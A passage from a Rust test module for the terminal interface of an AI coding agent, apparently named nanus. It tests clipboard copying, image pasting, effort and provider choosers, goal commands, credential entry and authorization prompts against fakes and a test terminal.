            assert!(view.has_selection(), "{code:?} selects a line edge");
        }
    }

    /// Draws the view into a test terminal and returns the buffer as text.
    ///
    /// A selection is made of *rendered* lines, so a test that means to select something has to render
    /// it first: there is nothing to point at until the view has drawn itself once.
    pub(super) fn drawn(view: &mut ViewState, width: u16, height: u16) -> String {
        let backend = ratatui::backend::TestBackend::new(width, height);
        let mut terminal = ratatui::Terminal::new(backend).expect("a test terminal always builds");
        let painted = terminal.draw(|frame| view.render(frame));
        assert!(painted.is_ok(), "rendering must not fail");
        let buffer = terminal.backend().buffer();
        let mut text = String::new();
        for row in 0..buffer.area.height {
            for column in 0..buffer.area.width {
                text.push_str(buffer.cell((column, row)).map_or(" ", |cell| cell.symbol()));
            }
            text.push('\n');
        }
        text
    }

    /// What a recording copier was given: the text it was asked to copy.
    type Copied = std::rc::Rc<std::cell::RefCell<String>>;

    /// A copier that records what it was asked to copy, and can be told to fail.
    ///
    /// Asynchronous like the real one, because that is what [`Copier`] is: the platform's clipboard is
    /// a program, so the fake has to have the same shape for the decision around it to be the same
    /// decision. Boxed and annotated rather than returned as `impl Fn`, because a closure that hands
    /// back a future borrowing its own argument only generalises to `for<'a> Fn` when it is checked
    /// against that type.
    pub(super) fn recording_copier(refuses: bool) -> (Copied, Box<Copier>) {
        let copied = std::rc::Rc::new(std::cell::RefCell::new(String::new()));
        let recorder = std::rc::Rc::clone(&copied);
        let take: Box<Copier> = Box::new(
            move |text: &str| -> LocalBoxFuture<'_, Result<crate::copy::Copied, String>> {
                let recorder = std::rc::Rc::clone(&recorder);
                let text = text.to_owned();
                Box::pin(async move {
                    if refuses {
                        return Err(String::from("no clipboard here"));
                    }
                    recorder.borrow_mut().push_str(&text);
                    Ok(crate::copy::Copied::System)
                })
            },
        );
        (copied, take)
    }

    /// Copying says what it did, and a copy that worked takes the selection away so a reader is not
    /// left looking at a highlight that has already been taken.
    #[test]
    fn copying_reports_where_the_text_went() {
        // Nothing is drawn, so there are no lines to copy: the interface says so rather than copying
        // an empty string, and drops the selection that no longer points at anything.
        let (status, gone) = nanus_kernel::runtime::block_on_local(async {
            let mut view = ViewState::new();
            view.select_range(crate::view::Place::start(0), crate::view::Place::end(0), 40);
            let (_, refused) = recording_copier(true);
            copy_selection(&refused, &mut view).await;
            (view.status.clone(), !view.has_selection())
        });
        assert!(status.contains("nothing is selected"), "{status}");
        assert!(gone, "and the stale selection is gone");

        // A drawn answer can be selected and copied, and the copy says how much went.
        let mut view = ViewState::new();
        view.transcript
            .push(Entry::prose(Role::Assistant, "the answer"));
        let text = drawn(&mut view, 60, 16);
        let row = u16::try_from(
            text.lines()
                .position(|line| line.contains("the answer"))
                .expect("the answer is drawn"),
        )
        .expect("a row within a terminal");
        let _ = view.begin_selection(0, row);
        view.drag_selection(60, row);
        let (copied, send) = recording_copier(false);
        let status = nanus_kernel::runtime::block_on_local(async {
            copy_selection(&send, &mut view).await;
            view.status.clone()
        });
        assert_eq!(copied.borrow().as_str(), "the answer");
        assert!(status.contains("copied"), "{status}");
        assert!(
            !view.has_selection(),
            "the highlight goes once it has been copied"
        );

        // A clipboard that refused says so, and leaves the selection standing so the reader can try
        // again or copy it by hand.
        let mut refusing = ViewState::new();
        refusing
            .transcript
            .push(Entry::prose(Role::Assistant, "the answer"));
        drawn(&mut refusing, 60, 16);
        let _ = refusing.begin_selection(0, row);
        refusing.drag_selection(60, row);
        let (_, refuses) = recording_copier(true);
        let status = nanus_kernel::runtime::block_on_local(async {
            copy_selection(&refuses, &mut refusing).await;
            refusing.status.clone()
        });
        assert!(status.contains("not copied"), "{status}");
        assert!(refusing.has_selection(), "the selection is still there");
    }

    /// `/copy` takes the newest answer without anyone having to point at it, which is the commonest
    /// thing a reader wants out of a transcript.
    #[test]
    fn the_copy_command_takes_the_newest_answer() {
        assert_eq!(
            route_submission(String::from("/copy"), true),
            Routed::Copy,
            "the command is routed rather than sent to the model"
        );

        let mut view = ViewState::new();
        view.transcript.push(Entry::prose(Role::User, "a question"));
        view.transcript
            .push(Entry::prose(Role::Assistant, "the answer"));
        drawn(&mut view, 60, 16);
        let (copied, send) = recording_copier(false);
        nanus_kernel::runtime::block_on_local(async {
            copy_last_answer(&send, &mut view).await;
        });
        assert!(
            copied.borrow().contains("the answer"),
            "{:?}",
            copied.borrow()
        );
        assert!(
            !copied.borrow().contains("a question"),
            "the question is not the answer: {:?}",
            copied.borrow()
        );
        assert!(view.status.contains("copied"), "{}", view.status);

        // A session with nothing to copy says so rather than clearing the clipboard.
        let mut empty = ViewState::new();
        drawn(&mut empty, 60, 16);
        let (nothing, send) = recording_copier(false);
        nanus_kernel::runtime::block_on_local(async {
            copy_last_answer(&send, &mut empty).await;
        });
        assert!(nothing.borrow().is_empty());
        assert!(empty.status.contains("no answer"), "{}", empty.status);
    }

    /// `Ctrl+C` takes the highlighted text out of a dialogue as readily as out of the transcript:
    /// that is the whole of "anywhere in the interface", and it is the path a reader takes when
    /// the thing they want is a line of the key list or a model row rather than an answer.
    #[test]
    fn ctrl_c_copies_the_highlighted_text_of_a_dialogue() {
        let mut view = ViewState::new();
        view.open_help();
        let text = drawn(&mut view, 60, 16);
        let row = u16::try_from(
            text.lines()
                .position(|line| line.contains("submit"))
                .expect("the key list is drawn"),
        )
        .expect("a row within a terminal");
        assert!(view.begin_screen_selection(0, row));
        view.drag_screen_selection(56, row);

        // The key is the whole entry point: it asks for a copy, and the loop does it.
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut view),
            Outcome::Copy
        ));
        assert!(view.help_open, "and the dialogue is left up");

        let (copied, send) = recording_copier(false);
        nanus_kernel::runtime::block_on_local(async {
            copy_selection(&send, &mut view).await;
        });
        let copied = copied.borrow().clone();
        assert!(copied.contains("submit"), "{copied:?}");
        assert!(
            !copied.contains("nanus"),
            "the title is not in it: {copied:?}"
        );
        assert!(view.status.contains("copied"), "{}", view.status);
    }

    /// A key that re-renders the transcript drops the selection, because the lines it named are not
    /// the lines it named any more.
    #[test]
    fn a_toggle_that_re_renders_drops_the_selection() {
        for code in ['o', 't', 'e', 'l'] {
            let mut view = ViewState::new();
            view.transcript
                .push(Entry::prose(Role::Assistant, "an answer"));
            drawn(&mut view, 60, 16);
            view.select_range(crate::view::Place::start(0), crate::view::Place::end(1), 60);
            assert!(view.has_selection(), "the selection is made");
            let _ = handle_key(key(KeyCode::Char(code), KeyModifiers::CONTROL), &mut view);
            assert!(
                !view.has_selection(),
                "Ctrl+{code} re-renders, so the selection goes"
            );
        }
    }

    /// The mouse: a press in the transcript starts a selection, a drag draws it, and the release ends
    /// it. This is the whole path a reader takes, from a cell to the characters under it.
    #[test]
    fn dragging_in_the_transcript_selects_the_rows_it_crossed() {
        let mut view = ViewState::new();
        view.transcript
            .push(Entry::prose(Role::Assistant, "copy me"));
        let text = drawn(&mut view, 60, 16);
        let row = u16::try_from(
            text.lines()
                .position(|line| line.contains("copy me"))
                .expect("the answer is drawn"),
        )
        .expect("a row within a terminal");

        handle_mouse(
            mouse(MouseEventKind::Down(MouseButton::Left), 0, row),
            &mut view,
        );
        handle_mouse(
            mouse(MouseEventKind::Drag(MouseButton::Left), 7, row),
            &mut view,
        );
        handle_mouse(
            mouse(MouseEventKind::Up(MouseButton::Left), 7, row),
            &mut view,
        );
        assert!(view.has_selection(), "the drag selected the answer");
        assert_eq!(view.selected_text().as_deref(), Some("copy me"));

        // The composer is not the transcript: a press on its own row is a caret, and a drag
        // from there takes any selection off rather than starting one.
        let mut typing = ViewState::new();
        typing
            .transcript
            .push(Entry::prose(Role::Assistant, "copy me"));
        let layout = drawn(&mut typing, 60, 16);
        let composer = u16::try_from(
            layout
                .lines()
                .position(|line| line.contains('›'))
                .expect("the composer is drawn"),
        )
        .expect("a row within a terminal");
        handle_mouse(
            mouse(MouseEventKind::Down(MouseButton::Left), 4, composer),
            &mut typing,
        );
        handle_mouse(
            mouse(MouseEventKind::Drag(MouseButton::Left), 8, composer),
            &mut typing,
        );
        assert!(
            !typing.has_selection(),
            "the composer is a caret, not a selection"
        );
    }

    /// A click moves the caret, and a mention menu follows the caret rather than the text: clicking
    /// away from the word being named closes it, which is what the event loop does by refreshing after
    /// a mouse event as well as after a key.
    #[test]
    fn a_click_that_leaves_the_word_closes_the_mention_menu() {
        let dir = tempfile::tempdir().expect("temp dir");
        std::fs::write(dir.path().join("main.rs"), "").expect("a file");
        let mut view = ViewState::new();
        let mut files = None;
        view.input.insert_str("look at @main.rs");
        refresh_mentions(&mut view, &mut files, dir.path().to_str());
        assert!(view.mention_open(), "the word is named");

        let text = drawn(&mut view, 60, 16);
        let row = u16::try_from(
            text.lines()
                .position(|line| line.contains("@main.rs"))
                .expect("the prompt is drawn"),
        )
        .expect("a row within a terminal");
        // Inside the composer, on the word before the mention rather than at its edge: the caret lands
        // somewhere in `look`, which names nothing.
        handle_mouse(
            mouse(MouseEventKind::Down(MouseButton::Left), 5, row),
            &mut view,
        );
        refresh_mentions(&mut view, &mut files, dir.path().to_str());
        assert!(
            !view.mention_open(),
            "the caret is before the `@`, so nothing is being named: {}",
            view.input.text()
        );
    }

    /// A press behind a dialogue does not move the caret — that would be a caret the reader cannot
    /// see — but it does start a *screen* selection, so the text of the dialogue itself can be
    /// copied out. That is the difference from the transcript selection: the highlight covers the
    /// cells that are on top, not whatever is hidden beneath them.
    #[test]
    fn a_press_behind_a_dialogue_selects_the_text_on_top() {
        let mut view = ViewState::new();
        view.transcript
            .push(Entry::prose(Role::Assistant, "some text"));
        let text = drawn(&mut view, 60, 16);
        let row = u16::try_from(
            text.lines()
                .position(|line| line.contains("some text"))
                .expect("the transcript is drawn"),
        )
        .expect("a row within a terminal");

        // The same drag with nothing in the way selects the transcript line itself.
        handle_mouse(
            mouse(MouseEventKind::Down(MouseButton::Left), 0, row),
            &mut view,
        );
        handle_mouse(
            mouse(MouseEventKind::Drag(MouseButton::Left), 5, row),
            &mut view,
        );
        assert!(
            view.has_selection(),
            "the transcript is not behind anything"
        );
        assert!(
            view.selected_text()
                .is_some_and(|text| text.contains("some")),
            "the transcript line under the pointer"
        );

        // With the key list up, the same drag selects what is drawn there, which is the list.
        view.clear_selection();
        view.open_help();
        assert!(view.modal_open(), "the key list is up");
        let covered = drawn(&mut view, 60, 16);
        let listed = u16::try_from(
            covered
                .lines()
                .position(|line| line.contains("submit"))
                .expect("the key list is drawn"),
        )
        .expect("a row within a terminal");
        handle_mouse(
            mouse(MouseEventKind::Down(MouseButton::Left), 0, listed),
            &mut view,
        );
        handle_mouse(
            mouse(MouseEventKind::Drag(MouseButton::Left), 20, listed),
            &mut view,
        );
        let copied = view.selected_text().expect("the dialogue is selectable");
        assert!(
            copied.contains("Enter"),
            "the list's own text is what is highlighted: {copied:?}"
        );
        assert!(
            !copied.contains("some text"),
            "not the transcript underneath it: {copied:?}"
        );
    }

    /// `Ctrl+V` writes the clipboard's image into the workspace and puts its path in the prompt.
    ///
    /// The reader is a stub, so this covers the decision rather than the clipboard: what the
    /// reader is told when there is nothing to paste, and that the file lands where the tools can
    /// reach it — inside the workspace, because `read_image` takes a path and the tools are rooted.
    #[test]
    fn a_pasted_image_becomes_a_path_in_the_prompt() {
        let dir = tempfile::tempdir().expect("temp dir");
        let root = dir.path().to_path_buf();
        let mut view = ViewState::new();
        let mut png = vec![0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a];
        png.extend_from_slice(b"the rest of a png");
        let reader = {
            let bytes = png.clone();
            move || Some(bytes.clone())
        };

        paste_image(&reader, root.to_str(), &mut view);
        let pasted = view.input.text();
        assert!(pasted.starts_with(".nanus/pasted/"), "{pasted}");
        assert!(
            pasted.ends_with("png"),
            "the extension says what it is: {pasted}"
        );
        assert_eq!(
            std::fs::read(root.join(&pasted)).expect("the image is written"),
            png,
            "the file is where the prompt says it is"
        );
        assert!(view.status.contains("pasted"), "{}", view.status);
        assert!(view.status.contains(&pasted), "{}", view.status);

        // The key is the entry point, and it asks for a paste rather than doing one: the
        // clipboard is read in the loop, which is where the side effects belong.
        let mut keys = ViewState::new();
        assert!(matches!(
            handle_key(key(KeyCode::Char('v'), KeyModifiers::CONTROL), &mut keys),
            Outcome::PasteImage
        ));
    }

    /// Nothing on the clipboard, or nowhere to put it: the reader is told, and the prompt is left
    /// exactly as it was rather than gaining a path to a file that does not exist.
    #[test]
    fn a_paste_that_cannot_happen_says_so_and_changes_nothing() {
        let dir = tempfile::tempdir().expect("temp dir");
        let root = dir.path().to_path_buf();
        let mut view = ViewState::new();
        view.input.insert_str("a draft");

        // A clipboard reader that found nothing image-shaped: the ordinary case on a machine where
        // the clipboard holds text.
        paste_image(&|| None, root.to_str(), &mut view);
        assert!(
            view.status.contains("nothing image-shaped"),
            "{}",
            view.status
        );
        assert_eq!(view.input.text(), "a draft", "the draft is untouched");

        // A reader that answered with text rather than an image is refused by the store, and the
        // draft is still untouched: writing it to a `.png` would be showing the model a lie.
        paste_image(
            &|| Some(b"a paragraph of text".to_vec()),
            root.to_str(),
            &mut view,
        );
        assert!(
            view.status.contains("could not be written"),
            "{}",
            view.status
        );
        assert_eq!(view.input.text(), "a draft");
        assert!(
            !root.join(crate::paste::PASTED_DIR).exists(),
            "nothing was created for it"
        );

        // And a source with no workspace says that rather than writing somewhere the tools cannot
        // read: a session record still has one, but a source that does not is not a panic.
        paste_image(&|| Some(vec![0x89, b'P', b'N', b'G']), None, &mut view);
        assert!(view.status.contains("no workspace"), "{}", view.status);
    }

    /// `Alt+T` steps the effort and sends what it stepped to.
    ///
    /// A cycle rather than a toggle, because only one of the four steps means "no thinking": a
    /// toggle would have to invent what "on" means for a reader who had already chosen `low`.
    /// A cycle through the steps the current model takes, wrapping round, each move sent to the
    /// agent. The steps are the model's own, so the key never lands on one the provider refuses.
    #[test]
    fn the_thinking_key_cycles_the_steps_the_model_takes() {
        let mut view = ViewState::new();
        view.model = Some(String::from("m"));
        view.model_efforts.insert(
            String::from("m"),
            vec![
                String::from("low"),
                String::from("high"),
                String::from("max"),
            ],
        );
        view.refresh_effort_levels();
        let mut source = Scripted::new(Vec::new());
        assert!(matches!(
            handle_key(key(KeyCode::Char('t'), KeyModifiers::ALT), &mut view),
            Outcome::CycleEffort
        ));

        // Nothing said which effort is in use, so the cycle starts at the model's first step.
        cycle_effort(&mut source, &mut view);
        assert_eq!(view.effort.as_deref(), Some("low"));
        assert_eq!(view.status, "thinking: low");

        // Then the rest, wrapping round rather than stopping at the top.
        for expected in ["high", "max", "low"] {
            cycle_effort(&mut source, &mut view);
            assert_eq!(
                view.effort.as_deref(),
                Some(expected),
                "the cycle wraps round"
            );
        }
        assert_eq!(
            source.requests.borrow().last(),
            Some(&Request::SetEffort {
                state: EffortState::Low
            })
        );
    }

    /// A model with no effort to choose says so rather than moving a step it does not take.
    #[test]
    fn the_thinking_key_says_so_when_the_model_takes_no_effort() {
        let mut view = ViewState::new();
        let mut source = Scripted::new(Vec::new());
        cycle_effort(&mut source, &mut view);
        assert!(view.status.contains("no effort"), "{}", view.status);
        assert!(source.requests.borrow().is_empty());
    }

    /// `/effort` opens a chooser over the current model's steps; a named step outside them is
    /// refused where the reader is looking rather than sent for the provider to refuse.
    #[test]
    fn the_effort_command_offers_only_the_models_steps() {
        let mut view = ViewState::new();
        view.model = Some(String::from("m"));
        view.model_efforts.insert(
            String::from("m"),
            vec![String::from("low"), String::from("high")],
        );
        view.refresh_effort_levels();
        let mut source = Scripted::new(Vec::new());

        open_effort_chooser(&mut view);
        assert!(view.effort_open, "{}", view.status);
        assert_eq!(view.selected_effort().as_deref(), Some("low"));

        let _ = handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        let outcome = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        assert!(!view.effort_open, "Enter closes the chooser");
        let Outcome::SetEffort(step) = outcome else {
            panic!("Enter asks for a step");
        };
        set_effort_word(&step, &mut source, &mut view);
        assert_eq!(view.effort.as_deref(), Some("high"));
        assert_eq!(view.status, "thinking: high");

        // A step the model does not take is refused here, and changes nothing.
        set_effort_word("max", &mut source, &mut view);
        assert!(view.status.contains("does not take"), "{}", view.status);
        assert_eq!(view.effort.as_deref(), Some("high"));

        // A model with no effort at all opens nothing and says so.
        view.effort_levels.clear();
        open_effort_chooser(&mut view);
        assert!(!view.effort_open);
        assert!(view.status.contains("no effort"), "{}", view.status);
    }

    /// `/provider` routes to the chooser and `/provider <name>` to a named switch.
    #[test]
    fn the_provider_command_opens_a_chooser_or_names_one() {
        assert_eq!(
            route_submission(String::from("/provider"), true),
            Routed::Provider(None)
        );
        assert_eq!(
            route_submission(String::from("/provider zai"), true),
            Routed::Provider(Some(String::from("zai")))
        );
    }

    /// `/goal` reads the goal, sets an objective, or moves the lifecycle, and the action is what
    /// reaches the agent — the interface cannot change a session it does not own.
    #[test]
    fn the_goal_command_reads_sets_and_moves_the_goal() {
        // The line chooses the action: a bare read, a lifecycle word, or an objective.
        assert_eq!(goal_action("/goal"), Ok(GoalAction::Status));
        assert_eq!(goal_action("/goal status"), Ok(GoalAction::Status));
        assert_eq!(goal_action("/goal pause"), Ok(GoalAction::Pause));
        assert_eq!(goal_action("/goal resume"), Ok(GoalAction::Resume));
        assert_eq!(goal_action("/goal clear"), Ok(GoalAction::Clear));
        assert_eq!(
            goal_action("/goal done"),
            Ok(GoalAction::Complete { note: None })
        );
        assert_eq!(
            goal_action("/goal abandon: the benchmark is flaky"),
            Ok(GoalAction::Abandon {
                note: Some(String::from("the benchmark is flaky"))
            })
        );
        assert_eq!(
            goal_action("/goal complete : the benchmark is green"),
            Ok(GoalAction::Complete {
                note: Some(String::from("the benchmark is green"))
            })
        );
        assert_eq!(
            goal_action("/goal reduce p95 latency below 120 ms"),
            Ok(GoalAction::Set {
                objective: String::from("reduce p95 latency below 120 ms")
            }),
            "everything after the command word is the objective"
        );

        // And the action is sent to the agent, which owns the session the goal belongs to.
        let mut source = Scripted::new(Vec::new());
        let mut view = ViewState::new();
        let action = goal_action("/goal ship the notes").unwrap_or_else(|error| panic!("{error}"));
        request_goal(action, &mut source, &mut view);
        assert_eq!(
            source.requests.borrow().clone(),
            vec![Request::Goal {
                action: GoalAction::Set {
                    objective: String::from("ship the notes")
                }
            }]
        );
    }

    /// An objective that merely *begins* with a lifecycle word is an objective: matching the first
    /// word read these as a clear, a completion, and a pause that dropped the rest of the line.
    /// A reason given to a word that keeps none is refused rather than silently dropped.
    #[test]
    fn an_objective_that_begins_with_a_lifecycle_word_is_still_an_objective() {
        for line in [
            "clear out the flaky tests",
            "done with the migration and then the docs",
            "pause waiting for CI",
            "resume the docs work",
            "complete the benchmark is green",
            "abandon the old parser",
        ] {
            assert_eq!(
                goal_action(&format!("/goal {line}")),
                Ok(GoalAction::Set {
                    objective: line.to_owned()
                }),
                "{line:?} is an objective"
            );
        }
        for line in ["/goal pause: waiting for CI", "/goal clear: all of it"] {
            let refused = goal_action(line).expect_err("a reason the agent cannot keep");
            assert!(refused.contains("takes no reason"), "{line}: {refused}");
        }
        // Routed as a sentence, not sent.
        assert!(matches!(
            route_submission(String::from("/goal pause: waiting"), true),
            Routed::Say(_)
        ));
    }

    /// `/goal` typed during the reader's own turn does not end it.
    ///
    /// The agent refuses a change while a turn runs, and a refusal is a `Failed` — which is how
    /// the interface learns a turn ended. Sent, the change dismissed an open approval the turn
    /// was still waiting on and flushed the next queued prompt into a busy session. So a change
    /// is refused here and never sent, and a read is sent, because the agent answers it.
    #[test]
    fn a_goal_command_during_a_turn_leaves_the_turn_alone() {
        let mut source = Scripted::new(Vec::new());
        let mut view = ViewState::new();
        view.begin_turn(1);
        view.enqueue(String::from("the next prompt"));
        apply(
            Frame::Approval {
                call_id: "a1".to_owned(),
                tool: "bash".to_owned(),
                reason: None,
            },
            &mut view,
        );
        let status = view.status.clone();

        request_goal(GoalAction::Clear, &mut source, &mut view);
        assert!(source.requests.borrow().is_empty(), "a change is not sent");
        assert!(view.busy, "the turn is still running");
        assert!(view.pending_approval.is_some(), "and still asking");
        assert!(view.has_queued(), "and the queue waits for it");

        request_goal(GoalAction::Status, &mut source, &mut view);
        assert_eq!(
            source.requests.borrow().clone(),
            vec![Request::Goal {
                action: GoalAction::Status
            }],
            "a read is sent"
        );
        apply(Frame::Goal { goal: None }, &mut view);
        assert!(view.busy, "the answer to a read does not end the turn");
        assert!(view.pending_approval.is_some());
        assert_eq!(view.status, status, "the status line is still the turn's");
    }

    /// A refused request ends nothing, where a failure ends the turn in front of the reader.
    ///
    /// A model switch the agent refuses mid-turn used to arrive as a `Failed`, which dismissed
    /// the turn's open approval and released the queue into a busy session. The other direction
    /// is pinned too: a `Failed` still ends the turn.
    #[test]
    fn a_refused_request_leaves_a_running_turn_alone() {
        let mut view = ViewState::new();
        view.begin_turn(1);
        view.enqueue(String::from("the next prompt"));
        apply(
            Frame::Approval {
                call_id: "a1".to_owned(),
                tool: "bash".to_owned(),
                reason: None,
            },
            &mut view,
        );
        apply(
            Frame::Refused {
                message: "no such model: x".to_owned(),
                code: None,
            },
            &mut view,
        );
        assert!(view.busy, "the turn is still running");
        assert!(view.pending_approval.is_some(), "and still asking");
        assert!(view.has_queued(), "and the queue waits for it");
        assert_eq!(
            view.transcript.entries().last().map(Entry::text),
            Some("no such model: x"),
            "the refusal is shown"
        );

        apply(
            Frame::Failed {
                message: "the turn failed".to_owned(),
            },
            &mut view,
        );
        assert!(!view.busy, "a failure does end it");
        assert!(view.pending_approval.is_none());
    }

    /// A goal frame that repeats what the transcript already shows is not drawn again unless
    /// the reader asked: attaching to a session with a goal replayed it from the log and then
    /// drew the attachment's frame about the same goal beneath it.
    #[test]
    fn a_goal_the_transcript_already_shows_is_not_drawn_twice() {
        let goal = nanus_domain::Goal::new("ship the notes", 1_000)
            .unwrap_or_else(|error| panic!("{error}"));
        let wire = GoalInfo {
            objective: String::from("ship the notes"),
            state: GoalState::Active,
            revision: goal.revision(),
            created_at_ms: 1_000,
            updated_at_ms: 1_000,
            note: None,
        };
        let mut view = ViewState::new();
        // What opening a session whose log ends on this goal leaves behind.
        view.goal_shown = Some(crate::replay::goal_line(Some(&goal)));

        apply(
            Frame::Goal {
                goal: Some(wire.clone()),
            },
            &mut view,
        );
        assert!(
            view.transcript.is_empty(),
            "the attachment's frame repeats the log"
        );

        // The reader asked: the answer is drawn even though it is the same goal.
        let mut source = Scripted::new(Vec::new());
        request_goal(GoalAction::Status, &mut source, &mut view);
        apply(
            Frame::Goal {
                goal: Some(wire.clone()),
            },
            &mut view,
        );
        assert_eq!(view.transcript.len(), 1, "a status read is always answered");

        // A different goal nobody here asked about — another viewer's change — is drawn.
        let paused = GoalInfo {
            state: GoalState::Paused,
            revision: wire.revision.saturating_add(1),
            ..wire
        };
        apply(Frame::Goal { goal: Some(paused) }, &mut view);
        assert_eq!(view.transcript.len(), 2, "a change is drawn");
    }

    /// The live notice and the replayed one are the same line for the same goal, in every phase
    /// and with a note, so a turn watched live and the same turn re-read agree — and so a view
    /// can tell that a frame repeats what the log already drew.
    #[test]
    fn the_live_and_replayed_goal_lines_agree() {
        let base = nanus_domain::Goal::new("ship the notes", 1_000)
            .unwrap_or_else(|error| panic!("{error}"));
        let note = Some(String::from("the benchmark is green"));
        let goals = [
            base.clone(),
            base.paused(note.clone(), 2_000)
                .unwrap_or_else(|error| panic!("{error}")),
            base.completed(note.clone(), 2_000)
                .unwrap_or_else(|error| panic!("{error}")),
            base.abandoned(note, 2_000)
                .unwrap_or_else(|error| panic!("{error}")),
        ];
        for goal in goals {
            let state = match goal.phase() {
                nanus_domain::GoalPhase::Active => GoalState::Active,
                nanus_domain::GoalPhase::Paused => GoalState::Paused,
                nanus_domain::GoalPhase::Complete => GoalState::Complete,
                nanus_domain::GoalPhase::Abandoned => GoalState::Abandoned,
            };
            let wire = GoalInfo {
                objective: goal.objective().to_owned(),
                state,
                revision: goal.revision(),
                created_at_ms: goal.created_at_ms(),
                updated_at_ms: goal.updated_at_ms(),
                note: goal.note().map(str::to_owned),
            };
            assert_eq!(
                goal_notice(Some(wire)),
                crate::replay::goal_line(Some(&goal)),
                "{goal:?}"
            );
        }
        assert_eq!(goal_notice(None), crate::replay::goal_line(None));
    }

    /// Once the agent answers a goal change, the status line stops saying it is waiting.
    #[test]
    fn the_status_line_settles_when_the_goal_answer_arrives() {
        let mut source = Scripted::new(Vec::new());
        let mut view = ViewState::new();
        request_goal(GoalAction::Clear, &mut source, &mut view);
        assert_eq!(view.status, "clearing the goal");
        apply(Frame::Goal { goal: None }, &mut view);
        assert_eq!(view.status, "ready");
    }

    /// A goal frame becomes the interface's own notice, and a session with no goal says so.
    #[test]
    fn a_goal_frame_is_written_as_a_notice() {
        let mut view = ViewState::new();
        apply(
            Frame::Goal {
                goal: Some(GoalInfo {
                    objective: String::from("reduce p95 latency"),
                    state: GoalState::Paused,
                    revision: 3,
                    created_at_ms: 0,
                    updated_at_ms: 0,
                    note: Some(String::from("waiting on the release window")),
                }),
            },
            &mut view,
        );
        let line = view
            .transcript
            .entries()
            .last()
            .map(Entry::text)
            .unwrap_or_default()
            .to_owned();
        assert!(line.contains("paused"), "{line}");
        assert!(line.contains("rev 3"), "{line}");
        assert!(line.contains("reduce p95 latency"), "{line}");
        assert!(line.contains("waiting on the release window"), "{line}");

        // A goal frame with no goal is how a clear and a status read on nothing both read.
        apply(Frame::Goal { goal: None }, &mut view);
        let cleared = view
            .transcript
            .entries()
            .last()
            .map(Entry::text)
            .unwrap_or_default()
            .to_owned();
        assert_eq!(cleared, "no goal is set");
    }

    /// A recording has no agent, so `/goal` says so rather than sending a request nowhere.
    #[test]
    fn the_goal_command_is_refused_on_a_recording() {
        let mut source = Scripted::recording(Vec::new());
        let mut view = ViewState::new();
        request_goal(GoalAction::Status, &mut source, &mut view);
        let line = view
            .transcript
            .entries()
            .last()
            .map(Entry::text)
            .unwrap_or_default()
            .to_owned();
        assert!(line.contains("recording"), "{line}");
    }

    /// Choosing a provider sends the switch; a "no credential" answer opens the question that
    /// stores a key and retries the switch it was asked for.
    #[test]
    fn choosing_a_provider_switches_or_offers_to_store_a_key() {
        let mut view = ViewState::new();
        view.provider = Some(String::from("deepseek"));
        view.plan = Some(String::from("api"));
        view.providers = vec![
            ProviderChoice {
                provider: String::from("zai"),
                plan: String::from("coding"),
                label: String::from("zai · coding"),
                env: String::from("ZAI_CODING_API_KEY"),
                refused: None,
            },
            ProviderChoice {
                provider: String::from("openai"),
                plan: String::from("subscription"),
                label: String::from("openai · subscription"),
                env: String::from("OPENAI_API_KEY"),
                refused: Some(String::from("needs a wire this build does not speak")),
            },
        ];
        let mut source = Scripted::new(Vec::new());

        open_provider_chooser(&mut view);
        assert!(view.provider_open, "{}", view.status);
        assert_eq!(
            view.selected_choice().map(|choice| choice.provider),
            Some(String::from("zai"))
        );

        // Enter on a usable row asks for the switch and remembers it.
        let outcome = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        assert!(!view.provider_open);
        let Outcome::SetProvider { provider, plan } = outcome else {
            panic!("Enter switches provider");
        };
        request_switch(&provider, &plan, &mut source, &mut view);
        assert_eq!(
            view.pending_switch.as_ref().map(|(p, _)| p.as_str()),
            Some("zai")
        );

        // The agent answers that there is no key: the question opens, naming the plan whose key is
        // wanted rather than the provider's own account.
        apply(
            Frame::NoCredential {
                provider: String::from("zai"),
                plan: Some(String::from("coding")),
                env: String::from("ZAI_CODING_API_KEY"),
            },
            &mut view,
        );
        assert!(view.credential_open);
        assert_eq!(view.credential_label(), "zai · coding");

        // `y` opens the masked field, and typing then Enter yields the credential to store.
        let _ = handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view);
        assert!(view.key_entry_open);
        for character in "sk-secret".chars() {
            let _ = handle_key(key(KeyCode::Char(character), KeyModifiers::NONE), &mut view);
        }
        assert_eq!(view.key_input, "sk-secret");
        let outcome = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        let Outcome::SetCredential {
            provider,
            plan,
            key,
        } = outcome
        else {
            panic!("Enter stores the key");
        };
        assert_eq!(provider, "zai");
        assert_eq!(
            plan.as_deref(),
            Some("coding"),
            "the plan is filed with the key"
        );
        store_credential(&provider, plan.as_deref(), &key, &mut source, &mut view);

        // Both requests left, in order: the store, then the switch that now sees the key. And the
        // key is not kept once it has been sent.
        let requests = source.requests.borrow();
        assert_eq!(requests.len(), 3, "{requests:?}");
        assert_eq!(
            requests[1],
            Request::SetCredential {
                provider: String::from("zai"),
                plan: Some(String::from("coding")),
                key: String::from("sk-secret"),
            }
        );
        assert_eq!(
            requests[2],
            Request::SetProvider {
                provider: String::from("zai"),
                plan: Some(String::from("coding")),
            }
        );
        assert!(view.key_input.is_empty(), "the key is not kept");
    }

    /// An authorization prompt names the page and the code, and hiding it keeps both within reach.
    #[test]
    fn an_authorization_prompt_names_the_page_and_the_code() {
        let mut view = ViewState::new();
        apply(
            Frame::AuthPrompt {
                provider: String::from("openai"),
                plan: Some(String::from("subscription")),
                url: String::from("https://auth.openai.com/codex/device"),
                code: String::from("ABCD-EFGH"),
            },
            &mut view,
        );
        assert!(view.auth_open);
        assert_eq!(view.auth_label(), "openai · subscription");
        assert_eq!(view.auth_code, "ABCD-EFGH");

        // Esc hides the note; the agent keeps polling, and the page and the code are still here:
        // the status line names the code and the transcript keeps the whole sentence, so a reader
        // who looked away before writing the code down has not lost it.
        let _ = handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        assert!(!view.auth_open);
        assert!(view.status.contains("continues"), "{}", view.status);
        assert!(view.status.contains("ABCD-EFGH"), "{}", view.status);
        assert_eq!(view.auth_code, "ABCD-EFGH", "the code is kept, not dropped");
